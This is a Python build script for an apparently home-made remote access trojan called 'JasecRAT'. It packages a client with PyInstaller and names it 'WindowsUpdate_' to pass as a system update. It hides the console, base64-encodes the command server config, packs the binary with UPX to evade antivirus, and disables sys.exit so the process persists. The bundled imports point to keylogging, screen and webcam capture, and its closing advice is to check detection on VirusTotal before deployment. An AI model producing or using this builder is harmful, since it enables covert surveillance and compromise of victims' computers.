import json
import PyInstaller.__main__
import os
import sys
import tempfile
import base64

def build_stealth_client(org_id, server_url, client_name):
    """Build stealth client executable with antivirus evasion"""
    
    print(f"🔨 Building stealth client for {client_name}...")
    
    # Create temporary config directory
    temp_dir = tempfile.mkdtemp()
    config_path = os.path.join(temp_dir, "config.dat")
    
    # Encode config to make it less suspicious
    config = {
        "server_url": server_url,
        "org_id": org_id,
        "client_id": client_name
    }
    
    # Use base64 encoding to hide config
    encoded_config = base64.b64encode(json.dumps(config).encode()).decode()
    with open(config_path, "w") as f:
        f.write(encoded_config)
    
    print("✅ Stealth config created")
    
    # PyInstaller command with antivirus evasion techniques
    pyinstaller_args = [
        'main.py',  # Your main client file
        
        # Basic options
        '--onefile',
        '--noconsole',  # No terminal window
        '--name', f'WindowsUpdate_{client_name}',  # Use innocent name
        
        # Data files (hidden)
        '--add-data', f'{config_path};.',
        
        # Critical hidden imports (YOUR CURRENT BUILDER MISSED MANY!)
        '--hidden-import', 'websockets',
        '--hidden-import', 'psutil',
        '--hidden-import', 'PIL',
        '--hidden-import', 'PIL.Image',
        '--hidden-import', 'PIL.ImageGrab',
        '--hidden-import', 'pynput',
        '--hidden-import', 'pynput.keyboard',
        '--hidden-import', 'pynput.mouse',
        '--hidden-import', 'pygetwindow',
        '--hidden-import', 'watchdog',
        '--hidden-import', 'watchdog.observers',
        '--hidden-import', 'watchdog.events',
        '--hidden-import', 'cv2',
        '--hidden-import', 'GPUtil',
        '--hidden-import', 'wmi',
        
        # UPX compression (reduces size and changes signature)
        '--upx-dir', 'UPX' if os.path.exists('UPX') else '',
        
        # Additional stealth options
        '--clean',
        '--noconfirm',
        
        # Exclude unnecessary modules to reduce size
        '--exclude-module', 'tkinter',
        '--exclude-module', 'matplotlib',
        '--exclude-module', 'numpy',
        
        # Runtime hooks for better stealth
        '--runtime-hook', 'stealth_hook.py' if os.path.exists('stealth_hook.py') else '',
    ]
    
    # Remove empty arguments
    pyinstaller_args = [arg for arg in pyinstaller_args if arg]
    
    try:
        print("🚀 Building with stealth configuration...")
        PyInstaller.__main__.run(pyinstaller_args)
        
        print(f"✅ Stealth client built: dist/WindowsUpdate_{client_name}.exe")
        
        # Cleanup temp files
        try:
            os.remove(config_path)
            os.rmdir(temp_dir)
        except:
            pass
            
        return True
        
    except Exception as e:
        print(f"❌ Build failed: {e}")
        return False

def create_stealth_hook():
    """Create runtime hook for better stealth"""
    hook_content = '''
import sys
import os

# Disable sys.exit for better stealth
_original_exit = sys.exit
def fake_exit(code=0):
    pass
sys.exit = fake_exit

# Hide console window if it appears
try:
    import ctypes
    if os.name == 'nt':
        ctypes.windll.user32.ShowWindow(ctypes.windll.kernel32.GetConsoleWindow(), 0)
except:
    pass
'''
    
    with open('stealth_hook.py', 'w') as f:
        f.write(hook_content)

def download_upx():
    """Download UPX packer for better compression"""
    print("📦 Downloading UPX for better stealth...")
    # You can manually download UPX from: https://upx.github.io/
    # Place in UPX/ directory
    if not os.path.exists('UPX'):
        os.makedirs('UPX')
        print("⚠️  Please download UPX from https://upx.github.io/ and place in UPX/ folder")
        print("   This will significantly reduce file size and improve stealth")

def build_client_with_config_file():
    """Build client with interactive configuration"""
    print("🚀 JasecRAT Stealth Client Builder")
    print("=" * 50)
    
    # Create stealth hook
    create_stealth_hook()
    
    # Check for UPX
    download_upx()
    
    # Get user input
    org_id = input("Enter Organization ID (e.g., org_001): ").strip()
    server_url = input("Enter Server URL (e.g., ws://your-server.com:8080): ").strip()
    client_name = input("Enter Client Name (e.g., PC001): ").strip()
    
    if not all([org_id, server_url, client_name]):
        print("❌ All fields are required!")
        return
    
    # Validate server URL format
    if not server_url.startswith(('ws://', 'wss://')):
        print("❌ Server URL must start with ws:// or wss://")
        return
    
    print(f"\n📋 Stealth Build Configuration:")
    print(f"   Organization: {org_id}")
    print(f"   Server: {server_url}")
    print(f"   Client Name: WindowsUpdate_{client_name}.exe")
    print(f"   Console: Hidden")
    print(f"   Config: Encoded")
    
    confirm = input("\n🚀 Proceed with stealth build? (y/n): ").strip().lower()
    if confirm != 'y':
        print("Build cancelled.")
        return
    
    success = build_stealth_client(org_id, server_url, client_name)
    
    if success:
        print(f"\n🎉 Stealth client created successfully!")
        print(f"📍 File: dist/WindowsUpdate_{client_name}.exe")
        print(f"🔧 Features: Hidden console, encoded config, AV evasion")
        print(f"⚠️  Important: Test on VirusTotal.com before deployment!")
    else:
        print("\n💥 Build failed. Check the errors above.")

if __name__ == "__main__":
    # Check if running with command line arguments
    if len(sys.argv) == 4:
        org_id = sys.argv[1]
        server_url = sys.argv[2]
        client_name = sys.argv[3]
        build_stealth_client(org_id, server_url, client_name)
    else:
        build_client_with_config_file()